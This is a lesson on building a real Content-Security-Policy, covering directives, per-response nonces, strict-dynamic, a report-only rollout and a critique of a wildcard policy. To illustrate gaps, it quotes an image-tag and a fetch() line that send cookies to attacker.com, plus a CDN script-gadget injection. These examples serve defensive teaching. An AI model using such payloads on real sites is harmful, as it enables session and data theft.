# L07 — Engineering a Real CSP: From Useless Boilerplate to a Policy That Stops XSS

> **The bouncer problem**: a Content-Security-Policy full of `'unsafe-inline'` is a guest list that says "everyone's on the list" — it looks official, changes nothing, and fools only the person who wrote it.

**Tier:** Advanced  ·  **Lesson handle:** A starting CSP for one page with each directive's purpose documented, a report-only rollout plan replacing `unsafe-inline` with nonces, and a review of one existing CSP noting what it does and does not stop.

---

## Intuition

Imagine your web application is a private venue — a members-only club. The club has a serious problem: anyone who gets inside the building can walk up to the microphone and start talking to the whole room. One night, an attacker slips a note into a printed program that reads "go to the microphone at 9pm and announce your credit card number." If people follow written instructions blindly, the attack succeeds.

CSP is the bouncer standing at the microphone, not at the front door. The front door (your server-side input validation and contextual output encoding) is still the primary defense — you still check IDs and turn away troublemakers before they enter. But CSP accepts that sometimes, despite everything, something uninvited gets into the room anyway: a stored XSS payload in a database field, a DOM manipulation via a third-party widget, a reflected snippet in an error message. When that happens, the bouncer checks a guest list before letting anything reach the microphone. If the script isn't on the list, it doesn't run. Full stop.

The guest list is the `Content-Security-Policy` response header. Every script, every stylesheet, every image, every outbound connection your page makes has to match a rule on that list. An injected `<script>` tag with attacker-controlled code is not on the list, so the browser refuses to execute it — even though the markup made it into the page.

Here is the uncomfortable truth that most "we have a CSP" teams don't want to hear: if your guest list says `'unsafe-inline'` anywhere near `script-src`, you have told the bouncer "actually, anyone who shows up in a `<script>` tag is pre-approved." That is not a guest list. That is a prop. It looks like security. It does nothing against the exact attack CSP was designed to block. Understanding why — and what to do instead — is the entire lesson.

---

## What's actually happening

### The threat model CSP addresses

Cross-site scripting (XSS) is the class of attack where an attacker gets their JavaScript executing inside another user's browser session on your origin. From that position, the attacker has effectively the same power as your own application code: they can read cookies (unless `HttpOnly` stops them), exfiltrate tokens, make authenticated requests, manipulate the DOM to show fake login prompts, silently log keystrokes. The attacker's script runs with the authority of your origin.

The primary defense against XSS is **contextual output encoding**: every piece of untrusted data placed into HTML is encoded for the exact context — HTML entities for body content, attribute encoding for attribute values, JS-safe encoding inside script blocks, URL encoding inside href values. When encoding is correct and complete, injected data becomes inert text, not executable markup.

CSP is explicitly the second layer. It does not prevent injection. It limits what injected content can do. The spec and the security community are consistent on this: treat CSP as blast-radius reduction for when encoding fails, not as a substitute for making it correct. A page with perfect contextual output encoding and no CSP is meaningfully safer than a page with bad encoding and a CSP. Get your encoding right first. Then layer in CSP.

With that framing set, CSP reduces blast radius in a specific way: the browser, upon receiving your `Content-Security-Policy` header, enforces it before executing any resource load or script. Injected markup still lands in the DOM. The browser still parses it. But when it goes to execute a `<script>` tag or attach an event handler or call `eval()`, it first checks the policy. If the source of that code isn't permitted, the browser blocks the execution and (optionally) fires a violation report. The attacker's script is stranded in the DOM like a note pinned to a locked door.

### The directive model

A CSP header is a semicolon-separated list of directives. Each directive names a resource type (or behavior) and a source list. The source list is a space-separated list of permitted origins, scheme prefixes, or special keyword tokens.

```
Content-Security-Policy: default-src 'self'; script-src 'self' cdn.example.com; img-src *
```

The browser applies the most specific directive that matches. If `script-src` is present, it governs scripts. If it is absent, the browser falls back to `default-src`. If neither is present, that resource type is unrestricted.

**`default-src`** is your safety net. Set it to `'self'` and everything that doesn't have a more specific directive is restricted to your own origin. This is not paranoia — it is the correct starting point. You will then add explicit directives to relax each category you actually need.

**`script-src`** governs which scripts can execute. This is the directive that makes or breaks your XSS protection. It controls:
- Scripts loaded via `<script src="...">` tags
- Inline `<script>` blocks (unless a nonce or hash permits them)
- Inline event handlers (`onclick="..."`, etc.)
- The `javascript:` URI scheme

**`style-src`** governs stylesheets. CSS injection is less dangerous than script injection but not harmless — injected styles can be used for clickjacking-adjacent attacks, UI spoofing, and data exfiltration via timing channels in some scenarios.

**`img-src`** governs images. Often set permissively (`img-src *`) because images can be loaded from many CDNs and tracking pixels are common. But an overly permissive `img-src` does allow image-based exfiltration — a payload like `<img src="https://attacker.com/steal?cookie=...">` will fire even when scripts are blocked, if `img-src` allows arbitrary origins. Something to think about.

**`connect-src`** governs outbound connections: `fetch()`, `XMLHttpRequest`, WebSockets, `EventSource`. This directive is underappreciated. An injected script that cannot execute inline (because `script-src` is tight) might still load via a `<script src="...">` if you've allowed a broad `script-src`. But a script that can execute and tries to phone home — to exfiltrate harvested tokens — will be stopped by a tight `connect-src`. If `connect-src` allows `*`, the script can call any server it wants. Forgetting `connect-src` is how you build a CSP that blocks script execution but still lets exfiltration work if execution slips through another vector.

**`frame-ancestors`** (covered in depth at rung 4) controls who may embed your page in a frame. It lives in CSP rather than having its own header now — `X-Frame-Options` is the legacy fallback.

**`base-uri`** restricts what `<base href="...">` elements can set as the document's base URL. This closes a subtle injection vector: if an attacker can inject a `<base>` tag, they can make all relative URLs resolve through their own server. Set `base-uri 'self'` or `base-uri 'none'` and the attack is blocked.

**`form-action`** restricts where forms may submit. Without this, an attacker who can inject a `<form>` can redirect user input — including passwords typed into legitimate-looking forms — to an external server. Set it to `'self'` and any injected form pointing elsewhere is blocked.

### The two values that gut your policy

`'unsafe-inline'` is the most commonly misunderstood CSP directive value in existence. It re-permits inline script — the `<script>` blocks, the `onclick` handlers, the `javascript:` URIs — that CSP's entire reason for existing is to block. When you write `script-src 'self' 'unsafe-inline'`, you are telling the browser: "run any inline script you find, regardless of where it came from." An XSS payload injected into the page is inline script. Your policy will not stop it. You have written a policy that looks real in a scanner report and does nothing protective.

Why does `'unsafe-inline'` exist at all? Because older applications are full of inline event handlers and inline script blocks that a developer added legitimately years ago. When they try to deploy a CSP, those legitimate inline scripts break. Rather than fixing them, someone adds `'unsafe-inline'` to make the errors go away, posts the header, and declares the task done. This is security theater in one of its most common forms.

`'unsafe-eval'` is the companion problem. It re-permits the use of `eval()`, `new Function()`, `setTimeout(string)`, and similar patterns that compile strings into executable code at runtime. These are dangerous primitives — any string that can be influenced by user input becomes a code-execution vector. Applications that use template engines or older AngularJS idioms often need this, and again the easy path is to permit it rather than fix the root cause.

A CSP that contains both `'unsafe-inline'` and `'unsafe-eval'` in `script-src` is not a CSP. It is a header that occupies a line in an HTTP response without changing anything about how code executes on the page.

### Keeping legitimate inline script safely: nonces and hashes

The real engineering challenge is: your application probably does have legitimate inline scripts. A small amount of server-rendered configuration, a third-party analytics snippet, some initialization code that needs to run before the main bundle loads. You need those to work. You cannot add `'unsafe-inline'`. What do you do?

**Nonces** are the preferred solution for server-rendered applications. A nonce (from "number used once") is a cryptographically random token your server generates fresh on every single response — not every deployment, not every day: every HTTP response. You place it in two places simultaneously:

1. The `Content-Security-Policy` header: `script-src 'nonce-r4nd0mT0k3n'`
2. On every legitimate inline `<script>` tag: `<script nonce="r4nd0mT0k3n">...</script>`

The browser checks: does the nonce on this script tag match the nonce in the policy? If yes, the script runs. If the nonce is absent or wrong, it is blocked. An attacker who can inject `<script>alert(1)</script>` into the page does not know what the nonce for this response is — they would have had to read the response header as it was generated server-side. They can't. Their script is blocked. Your legitimate scripts, which carry the nonce your server put there, continue to work.

```mermaid
sequenceDiagram
    participant S as Server
    participant B as Browser
    participant L as Legit inline script
    participant A as Attacker-injected script

    S->>B: Response, header script-src 'nonce-r4nd0m'
    S->>B: Body contains script nonce="r4nd0m"
    Note over A: Injected script has no nonce, attacker never saw the header
    B->>B: Compare each inline script's nonce to the policy nonce
    B->>L: Nonce matches, execute
    B--xA: Nonce missing or wrong, blocked
```
*The nonce is the link between header and tag, legitimate script carries it, injected script cannot guess it.*

The security guarantee collapses entirely if you reuse nonces. If the nonce is static — the same value every response, or per-session rather than per-response — an attacker who can read any previous response (or has visited your site themselves) knows the nonce. They inject `<script nonce="that-nonce">...</script>` and it runs. Generate a fresh cryptographically random nonce per response. This is not optional.

**Hashes** are the alternative for scripts whose content is fixed and known at deploy time. You compute the SHA-256 (or SHA-384, SHA-512) hash of the script's exact content, base64-encode it, and place it in the policy:

```
script-src 'sha256-base64encodedHashHere=='
```

The browser computes the hash of any inline script it encounters and compares it against the policy. If they match, the script runs. If the content differs by even one character, it is blocked. This works well for small, static initialization snippets. It does not work for scripts that contain dynamic content — the hash would change every response, making it impractical to specify in a header.

**`strict-dynamic`** solves a different problem. Once you have nonce-based inline scripts working, those scripts often need to load further scripts dynamically — perhaps a module loader that fetches chunks. If your `script-src` only lists `'nonce-...'` and `'self'`, dynamically created `<script>` elements inserted by your nonce-trusted scripts will be blocked unless their source is explicitly listed. `strict-dynamic` tells the browser: "any script already trusted — via nonce or hash — is permitted to load further scripts, propagating trust dynamically, without those further scripts needing their own nonce or explicit host allow-list entry." It makes nonce/hash-based CSPs practical for modern JavaScript applications that use dynamic imports and module loading. Notably, `strict-dynamic` also ignores host-based allow-list entries in supporting browsers — the nonce or hash becomes the trust mechanism, and host entries become fallbacks for older browsers.

### The spectrum from no policy to tight policy

It is worth naming the spectrum explicitly because it clarifies where effort has real payoff:

**No CSP at all.** Every inline script runs. Every resource load is permitted. XSS is unconstrained. The attacker gets full script execution, can call any server, exfiltrate anything accessible from the page.

**CSP with `'unsafe-inline'` in `script-src`.** Header is present. Scanner shows green. XSS is still unconstrained. Inline injected scripts still run. The policy stops exactly nothing it claims to stop. The only meaningful protection is whatever `img-src` or `connect-src` restrictions might limit exfiltration — but if `connect-src` is also permissive, even that is absent.

**CSP with host allow-lists and no `'unsafe-inline'`.** Inline scripts are blocked. Injected `<script>` tags without a nonce are blocked. But the attacker may still be able to load a script from any origin in your allow-list — if you list `https://cdn.example.com`, and the attacker can find any script on that CDN that acts as a gadget (a "script gadget" attack), they can inject `<script src="https://cdn.example.com/angular.min.js">` and potentially leverage framework features to execute arbitrary code. The allow-list is only as tight as the domains in it.

**Nonce-based CSP without `'unsafe-inline'`.** Inline scripts require the correct per-response nonce. Injected scripts without the nonce are blocked. This is a meaningfully protective policy. It does not stop loading from arbitrary external hosts unless `script-src` also omits broad host entries — which `strict-dynamic` helps manage in modern browsers by making nonces the trust mechanism and deprioritizing host entries.

**Tight nonce/hash + `strict-dynamic` + narrow `connect-src`.** This is the configuration that actually reduces XSS blast radius in practice. Injected inline scripts are blocked. External scripts not loaded by a trusted script are blocked. Even if a script manages to execute through some residual vector, `connect-src` limits where it can phone home.

```mermaid
flowchart TD
    A["No CSP at all<br/>(XSS unconstrained)"] --> B["CSP with 'unsafe-inline'<br/>(looks real, blocks nothing)"]
    B --> C["Host allow-lists,<br/>no 'unsafe-inline'<br/>(blocked unless gadget on allowed host)"]
    C --> D["Nonce-based CSP<br/>(injected scripts blocked)"]
    D --> E["Nonce/hash + strict-dynamic<br/>+ narrow connect-src<br/>(blast radius actually reduced)"]
```
*Each rung closes a specific gap the previous one left open, no rung skips ahead on its own.*

### Report-only rollout: seeing the app's real shape before enforcing

The most important operational tool in CSP deployment is `Content-Security-Policy-Report-Only`. This header has identical syntax to `Content-Security-Policy` but enforces nothing — the browser evaluates what would be blocked, generates a JSON violation report, and sends it to your reporting endpoint. The page works exactly as before. You see exactly what your policy would break.

This matters because modern web applications are complex. They use analytics, monitoring, A/B testing tools, support widgets, embedded maps, and advertising systems, all of which load scripts and stylesheets from dozens of origins. A developer writing a CSP from memory will miss most of them. Deploying an enforcing policy without a report-only phase will break the application for real users in ways you won't discover until your support queue fills up.

The correct rollout sequence is:

1. Start with a permissive report-only policy that at least captures violations from a tight starting point.
2. Collect reports for a meaningful period — days to weeks depending on traffic.
3. Analyze what the reports reveal about your application's actual resource loading.
4. Add necessary origins to allow-lists, convert inline scripts to use nonces, remove unnecessary `'unsafe-inline'` values.
5. Gradually tighten the policy while continuing to collect reports.
6. When violations are only from attacker-probing or third-party noise, flip the header name from `Report-Only` to enforcing.
7. Continue running a parallel `Report-Only` header for the next iteration.

```mermaid
stateDiagram-v2
    [*] --> ReportOnly: permissive report-only policy
    ReportOnly --> Collecting: collect violations, days to weeks
    Collecting --> Analyzing: analyze what reports reveal
    Analyzing --> Tightening: add origins, add nonces, drop unsafe-inline
    Tightening --> Collecting: keep collecting
    Tightening --> Enforcing: violations are only noise or probes
    Enforcing --> ReportOnly: next tighter iteration runs in parallel
```
*The policy never really finishes, each enforcing release opens a new report-only cycle behind it.*

The reporting endpoint receives a JSON body for each violation. The format includes the blocked URI, the violated directive, the source file and line where the violation occurred, and the document URI. This gives you a map of your application's actual resource dependencies — far more accurate than guessing.

---

## The workflow (copy this)

**Goal:** A CSP that reduces XSS blast radius on one page, with documentation, a report-only rollout plan, and no `'unsafe-inline'` in the final enforcing version.

1. **Inventory the page's resources.** Open browser dev tools, load the page, switch to the Network tab. Note every domain from which scripts, styles, images, fonts, and XHR/fetch calls originate. Note every inline `<script>` block and every `onclick`-style inline event handler. This is your baseline.

2. **Author a starting policy in report-only mode.** Write a policy that covers the resource types you observed, using `'self'` as the base and explicit host entries for external origins you saw. Do not include `'unsafe-inline'` unless you are documenting it as a known debt. Add `'unsafe-inline'` with a comment noting it must be replaced. Add a reporting endpoint you control.

   ```
   Content-Security-Policy-Report-Only: default-src 'self'; script-src 'self' 'unsafe-inline'; style-src 'self' 'unsafe-inline'; img-src 'self' data: https://analytics.example.com; connect-src 'self' https://api.example.com; form-action 'self'; base-uri 'self'; report-uri /csp-report
   ```

3. **Document each directive.** For every directive in the policy, write one sentence explaining why it is there and what attack it addresses. This documentation forces clarity: if you cannot explain why `connect-src` allows a particular origin, you probably should not allow it.

4. **Collect reports for several days.** Watch the reporting endpoint. Categorize violations: expected (from inline code you know about), surprising (from a third-party widget you hadn't noticed), or noise (from browser extensions injecting their own scripts, which you can ignore — CSP cannot govern extension scripts). Each surprising violation reveals a dependency you need to either accommodate or eliminate.

5. **Replace `'unsafe-inline'` with nonces.** In your server rendering layer, generate a cryptographically random nonce per response. Insert it into `script-src` in the policy header. Add the `nonce="..."` attribute to every inline `<script>` tag and inline event handler (or refactor event handlers to external script files). Verify the legitimate scripts still work. Update the report-only header.

6. **Narrow the source lists.** Audit host entries in `script-src`. Replace broad CDN entries (entire CDN domains) with specific paths where possible. Consider whether any origin can be removed entirely by inlining or self-hosting the resource.

7. **Test the report-only policy at production traffic scale.** Run it for a week. When violations are down to extension noise and attacker probes (random paths, framework gadget attempts), you are ready.

8. **Flip to enforcing.** Change the header name from `Content-Security-Policy-Report-Only` to `Content-Security-Policy`. Keep a parallel `Report-Only` header with the next, tighter iteration of the policy running simultaneously.

9. **Review the existing policy quarterly.** Application dependencies change. New third-party scripts get added. Nonce generation code might get broken by a refactor. Treat the CSP as living policy that needs maintenance.

---

## Produce the artifact

### Part 1: Annotated starting CSP

```http
Content-Security-Policy-Report-Only:
  default-src 'self';
  script-src 'self' 'nonce-REPLACE_PER_RESPONSE' https://cdn.example.com;
  style-src 'self' https://fonts.googleapis.com;
  font-src 'self' https://fonts.gstatic.com;
  img-src 'self' data: https://analytics.example.com;
  connect-src 'self' https://api.example.com https://analytics.example.com;
  frame-ancestors 'none';
  base-uri 'self';
  form-action 'self';
  report-uri /csp-report
```

**Directive documentation (produce this alongside the header):**

| Directive | Permitted sources | Why |
|---|---|---|
| `default-src` | `'self'` | Fallback for any type not explicitly listed; starts locked to own origin |
| `script-src` | `'self'`, nonce, cdn.example.com | Scripts must come from own origin or the delivery CDN; nonce required for inline scripts; no `'unsafe-inline'` |
| `style-src` | `'self'`, Google Fonts CSS | Styles from own origin and Google Fonts CSS API only |
| `font-src` | `'self'`, Google Fonts static | Fonts served from gstatic; if removed, Google Fonts CSS will load but fonts will 404 |
| `img-src` | `'self'`, data URIs, analytics | Inline images (data:) for UI components; analytics pixel |
| `connect-src` | `'self'`, API, analytics | Outbound fetch/XHR limited to own backend and known analytics domain; limits exfiltration if a script executes |
| `frame-ancestors` | `'none'` | Page must not be framed; eliminates clickjacking vector |
| `base-uri` | `'self'` | Prevents injected `<base>` tags redirecting relative URLs through attacker server |
| `form-action` | `'self'` | Forms may only submit to own origin; injected forms pointing externally are blocked |
| `report-uri` | `/csp-report` | Violations sent here while in report-only mode; keep this path active after enforcing too |

### Part 2: Report-only rollout plan

```
Phase 1 — Baseline (Week 1-2)
  Header: Content-Security-Policy-Report-Only (permissive, captures all violations)
  Goal: Inventory real dependencies. Watch /csp-report for all violation types.
  Action: Categorize every unique blocked-uri + violated-directive pair.

Phase 2 — Nonce migration (Week 3)
  Action: Generate per-response nonce in middleware. Add nonce to all inline <script> tags.
          Add nonce to CSP script-src. Remove 'unsafe-inline'.
  Header: Still Report-Only. Verify zero violations from own inline scripts.
  Do NOT proceed if legitimate inline scripts are still blocking.

Phase 3 — Narrow source lists (Week 4)
  Action: Remove any script-src host entries no longer needed after nonce migration.
          Audit connect-src for origins that are no longer used.
  Header: Still Report-Only. Run at production traffic volume for several days.

Phase 4 — Enforce (Week 5+)
  Action: Rename header to Content-Security-Policy.
          Run a parallel Content-Security-Policy-Report-Only with next tighter iteration.
  Monitor: Treat any spike in violations as an incident; roll back to Report-Only if
           legitimate traffic is affected.

Nonce generation requirement:
  - Minimum 128 bits of entropy from a cryptographically secure source
  - Generated fresh for EVERY HTTP response (not per session, not per deployment)
  - Never logged, never reused
  - Framework examples: crypto.randomBytes(16).toString('base64') in Node.js
```

### Part 3: Reviewing an existing policy

When reviewing a CSP you did not write, answer these questions in order:

```
CSP under review:
Content-Security-Policy: default-src *; script-src * 'unsafe-inline' 'unsafe-eval'; style-src * 'unsafe-inline'; img-src *; report-uri /report

WHAT THIS POLICY STOPS:
- Nothing meaningful for XSS. script-src includes both * and 'unsafe-inline',
  meaning any inline script from any origin runs unconstrained. An injected
  <script> tag executes. An injected onclick handler executes.
- 'unsafe-eval' also permits eval() and Function() — dynamic code execution
  from strings is unrestricted.
- Wildcard * in script-src means scripts from any host load.
- No connect-src restriction: exfiltration via fetch() to arbitrary servers
  is unconstrained.
- No form-action restriction: injected forms submit anywhere.
- No base-uri restriction: injected <base> tags can redirect all relative URLs.
- No frame-ancestors: page can be framed by any origin (clickjacking vector).

WHAT THIS POLICY DOES:
- Provides a reporting endpoint, which is genuinely useful for monitoring.
- Occupies a line in the response headers (security theater otherwise).

VERDICT: This is a non-policy. It scores poorly on every axis:
- Does not reduce XSS blast radius
- Does not limit exfiltration
- Does not prevent form submission hijacking
- Does not prevent base tag injection
- Does not address clickjacking

PRIORITY FIXES (in order of impact):
1. Remove 'unsafe-inline' from script-src; implement nonces
2. Remove 'unsafe-eval'; fix code patterns that require it
3. Replace * in script-src with explicit host allow-list
4. Add connect-src with explicit origins
5. Add frame-ancestors 'none' or 'self'
6. Add form-action 'self'
7. Add base-uri 'self'
```

---

## Pitfalls

**Pitfall 1: Shipping CSP with `'unsafe-inline'` and believing you are protected.**
The tell: your scanner shows a CSP is present and marks the finding green. You believe XSS is mitigated. Your `script-src` contains `'unsafe-inline'`. A proof-of-concept `<script>alert(1)</script>` injected into the page executes without the browser touching the policy.
Fix: Search your CSP value for the literal string `unsafe-inline`. If it appears in `script-src`, the policy does not block inline XSS. Plan the nonce migration immediately. Until then, document this as an open gap — do not let it masquerade as a closed one.

**Pitfall 2: Treating CSP as a substitute for output encoding.**
The tell: the team deprioritizes fixing a SQL-injection-caused XSS because "we have CSP." The attacker exfiltrates session cookies via a DOM gadget that was already trusted (e.g., an existing allowed script that performs `document.location` redirects based on query parameters).
Fix: CSP reduces blast radius when encoding fails. It does not eliminate XSS. Fix the encoding. CSP is a backup, not a replacement. The order of operations: encoding first, CSP second.

**Pitfall 3: Going straight to enforcing and breaking the application.**
The tell: a developer ships an enforcing CSP to production on a Monday morning. By Monday afternoon, the support team is fielding reports that the checkout widget, the support chat, and the analytics dashboard have all stopped working. The developer adds `'unsafe-inline'` and two CDN wildcards under pressure within the hour, defeating the entire point.
Fix: Always start with `Content-Security-Policy-Report-Only`. Collect violations at production traffic scale. Never skip this phase, regardless of how thorough you believe your dev-environment testing to be. Third-party scripts and browser-extension interactions reveal dependencies you will not predict.

**Pitfall 4: Reusing nonces across responses.**
The tell: to "simplify" the implementation, the nonce is generated once at application startup, stored in an environment variable, and stamped into every response. It is the same string on every page load. An attacker who visits the site reads the nonce from the page source, crafts a payload containing `<script nonce="that-value">`, and injects it via an XSS vector. The nonce provides exactly zero protection.
Fix: The nonce must be generated fresh per HTTP response by a cryptographically secure random source. It is a one-time-use token, not a configuration value. Review the nonce generation site in code and ensure it is in the request-handling path, not in application initialization.

**Pitfall 5: Forgetting `connect-src`, leaving exfiltration open.**
The tell: the team implements a tight `script-src` with nonces. They congratulate themselves. A penetration tester notes that even if an attacker cannot inject a script that runs inline, a stored XSS payload that somehow executes (via a residual vector) can call `fetch('https://attacker.com?data=' + document.cookie)` because `connect-src` is absent and defaults to the `default-src` wildcard (or is explicitly set to `*`). All sensitive data reachable from the page can be exfiltrated.
Fix: Set `connect-src` explicitly, listing only the API endpoints and analytics services your application actually calls. This does not require anything from the inline-script threat model to be solved — it layers defense for exfiltration regardless of how the attacker's script executes.

**Pitfall 6: Allow-listing entire CDN domains.**
The tell: `script-src` includes `https://cdn.example.com`. You intend to allow one specific library. But `cdn.example.com` hosts thousands of JavaScript files, including older versions of popular frameworks with known script gadget vulnerabilities. An attacker injects `<script src="https://cdn.example.com/angular.min.js@1.5.0"></script>` and uses an Angular expression injection gadget to execute arbitrary code from an Angular template attribute, bypassing your CSP entirely even though no inline script ran.
Fix: Allow-list specific paths where possible (`https://cdn.example.com/mylib/1.2.3/mylib.min.js`). Better: self-host critical scripts and remove external CDN dependencies entirely. Use `strict-dynamic` to deprioritize host-based entries in modern browsers, making the nonce the trust mechanism rather than the host.

---

## Terms used

- **Content-Security-Policy (CSP):** A response header that restricts where resources may load from and whether inline script runs, reducing the blast radius of XSS.
- **Directive:** A single CSP rule governing one resource type or behavior (e.g., `script-src`).
- **Source list:** The set of permitted sources for a CSP directive — a space-separated combination of origin hosts, scheme prefixes, and special keyword tokens.
- **default-src:** The CSP fallback directive used when a more specific directive (like `script-src`) is not set; defines the baseline for all resource types.
- **script-src:** The CSP directive controlling permitted sources for JavaScript — the most security-critical directive in the policy.
- **style-src:** The CSP directive controlling permitted sources for CSS stylesheets.
- **img-src:** The CSP directive controlling permitted sources for images.
- **connect-src:** The CSP directive controlling permitted destinations for outbound connections — `fetch()`, `XMLHttpRequest`, WebSockets, `EventSource`. Controls exfiltration even when script execution partially succeeds.
- **base-uri:** A CSP directive restricting what the document base URL can be set to, blocking `<base>` tag injection attacks.
- **form-action:** A CSP directive restricting where HTML forms may submit their data, blocking injected forms that redirect user input to attacker servers.
- **frame-ancestors:** The CSP directive specifying which origins may embed the page in a frame; the modern replacement for `X-Frame-Options`.
- **unsafe-inline:** A CSP source-list value that re-permits inline script execution — the exact capability CSP exists to restrict. Makes `script-src` effectively non-protective against XSS.
- **unsafe-eval:** A CSP source-list value that re-permits dynamic code evaluation (`eval()`, `new Function()`, etc.), removing protection against a second class of script execution vectors.
- **Nonce:** A random per-response token placed on an allowed inline `<script>` tag and matched by the CSP header, permitting necessary inline script without using `'unsafe-inline'`. Must be fresh and cryptographically random per response.
- **Hash (CSP):** A precomputed hash of an inline script's exact content listed in the `script-src` policy, so that specific static script is permitted without `'unsafe-inline'`.
- **strict-dynamic:** A CSP source-list value that propagates trust from nonce- or hash-trusted scripts to scripts they load dynamically, making nonce-based policies practical for applications that use dynamic imports.
- **Report-only mode:** A CSP delivered via `Content-Security-Policy-Report-Only` that enforces nothing but sends violation reports to a reporting endpoint, enabling safe policy discovery and rollout.
- **Reporting endpoint:** A URL the browser sends CSP violation reports to — a JSON object describing what was blocked, which directive was violated, and where in the document the violation occurred.
- **XSS (cross-site scripting):** Attacker-controlled script executing in another user's browser session on a target origin; the class of attack CSP reduces blast radius for.
- **Contextual output encoding:** Encoding untrusted data for the exact output context (HTML body, attribute, JavaScript, URL); the primary XSS defense that CSP is designed to backstop.
- **Blast radius:** The scope of damage if an attack succeeds; CSP's purpose is to limit this when XSS injection occurs despite primary defenses.
- **Security theater:** A control that appears protective but changes nothing real about the threat model; a CSP with `'unsafe-inline'` is the canonical example.

---

## Going deeper

**Read:**
- The MDN documentation on Content-Security-Policy is the clearest reference for directive syntax and keyword tokens. It is worth reading cover to cover at this stage rather than consulting it piecemeal.
- The W3C CSP specification's "integration with fetch" section explains precisely when and how the browser evaluates policy — useful for understanding `strict-dynamic`'s trust propagation semantics.
- Research on "script gadget attacks" (the phrase "bypassing CSP via script gadgets" will surface the relevant work) explains why host-based allow-lists that include whole CDN domains are weaker than they appear.

**Practice:**
- Take any page you have access to, deploy a `Content-Security-Policy-Report-Only` with a tight policy and a local reporting endpoint, load the page, and read every violation report. Trace each violation back to the line of code or third-party script that caused it. This exercise — more than any reading — teaches you what a real application's CSP dependency graph looks like.
- Implement nonce generation in a small server-rendered application. Write a middleware that generates the nonce, places it in the response header, and makes it available to the template layer. Verify that after adding the nonce to all inline `<script>` tags, the page works and an injected `<script>alert(1)</script>` without the nonce is blocked.
- Find a published site's CSP (any major web property will do — view-source or the Network tab), write a brief analysis of what it stops and what it does not. Note specifically: does it contain `'unsafe-inline'`? Does it have a narrow `connect-src`? Does it use nonces or hashes?

**Bridge to Rung 8:**
CSP is the headline act of the security headers story, but it is not the complete cast. Rung 8 covers the supporting characters: `Referrer-Policy` (controlling how much of your URL leaks to third parties), `Permissions-Policy` (disabling browser features your application does not use), the `X-Content-Type-Options: nosniff` header (closing a browser sniffing vector that predates CSP), and the COOP/COEP/CORP family (the headers that enable cross-origin isolation and protect against side-channel attacks). It also covers Subresource Integrity — the mechanism that pins a hash onto externally-loaded scripts so that a tampered CDN file is rejected by the browser before executing. SRI is the direct complement to `script-src` host entries: rather than trusting a host, you trust a specific file at a specific hash, closing the door that broad CDN allow-lists leave open.
